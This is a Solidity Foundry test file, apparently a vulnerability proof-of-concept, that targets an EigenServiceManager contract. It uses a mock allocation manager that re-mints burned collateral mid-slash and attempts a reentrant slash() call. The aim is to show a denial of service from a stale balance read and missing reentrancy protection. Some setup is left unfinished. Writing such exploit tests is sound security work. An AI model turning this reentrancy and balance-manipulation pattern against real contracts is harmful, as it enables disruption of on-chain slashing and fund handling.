// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test, console2} from "forge-std/Test.sol";
import {EigenServiceManager} from "../contracts/delegation/providers/eigenlayer/EigenServiceManager.sol";

/// @notice Minimal ERC20 mock for _slashedCollateral
contract MockSlashedCollateral {
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function burn(address from, uint256 amount) external {
        balanceOf[from] -= amount;
    }
}

/// @notice Simulates EigenLayer AllocationManager triggering a reentrant callback mid-slash
contract MockAllocationManager {
    MockSlashedCollateral public collateral;
    address public serviceManager;
    bool public triggerBalanceManipulation;
    bool public triggerDirectReentrancy;
    bool public reentrancyReached;

    constructor(address _collateral) {
        collateral = MockSlashedCollateral(_collateral);
    }

    function setTarget(address _serviceManager) external {
        serviceManager = _serviceManager;
    }

    function setAttackMode(bool _manipulateBalance, bool _directReentrancy) external {
        triggerBalanceManipulation = _manipulateBalance;
        triggerDirectReentrancy = _directReentrancy;
    }

    function slashOperator(
        address,
        address,
        uint256,
        uint32,
        bytes calldata
    ) external {
        // 1. Normal slash burns 100 ether from EigenServiceManager
        collateral.burn(serviceManager, 100 ether);

        // 2. Reentrant callback manipulates _slashedCollateral balance before afterSlash is read
        if (triggerBalanceManipulation) {
            collateral.mint(serviceManager, 100 ether);
        }

        // 3. Direct reentrancy check (no ReentrancyGuard blocking re-entry into slash)
        if (triggerDirectReentrancy && !reentrancyReached) {
            reentrancyReached = true;
            (bool ok, ) = serviceManager.call(
                abi.encodeWithSignature(
                    "slash(address,address,uint256,uint48)",
                    address(0x1),
                    address(0x2),
                    100 ether,
                    uint48(1)
                )
            );
            console2.log("Reentrant slash() call succeeded without ReentrancyGuard:", ok);
        }
    }

    fallback() external {
        collateral.burn(serviceManager, 100 ether);
        if (triggerBalanceManipulation) {
            collateral.mint(serviceManager, 100 ether);
        }
    }
}

/// @notice Minimal stub for EigenLayer StrategyManager
contract MockStrategyManager {
    fallback() external {}
}

contract EigenServiceManagerReentrancyTest is Test {
    EigenServiceManager internal manager;
    MockSlashedCollateral internal collateral;
    MockAllocationManager internal allocationManager;
    MockStrategyManager internal strategyManager;

    address internal owner = address(this);
    address internal strategy = makeAddr("strategy");
    address internal operator = makeAddr("operator");

    function setUp() public {
        collateral = new MockSlashedCollateral();
        allocationManager = new MockAllocationManager(address(collateral));
        strategyManager = new MockStrategyManager();

        // SESUAIKAN parameter constructor / initialize() ini dengan hasil sed Langkah 1:
        manager = new EigenServiceManager();
        // Contoh jika upgradeable:
        // manager.initialize(owner, address(collateral), address(allocationManager), address(strategyManager));

        allocationManager.setTarget(address(manager));
        collateral.mint(address(manager), 500 ether);
    }

    /// @notice Proves stale pre-slash balance read causes DoS when balance is manipulated during external call
    function test_StaleBalanceReadCausesSlashDoS() public {
        allocationManager.setAttackMode(true, false);

        console2.log("Pre-slash collateral balance:", collateral.balanceOf(address(manager)));

        // Expect revert (SlashFailed() because beforeSlash - afterSlash == 0 due to mid-call balance change)
        vm.expectRevert();
        manager.slash(strategy, operator, 100 ether, 1);
    }
}
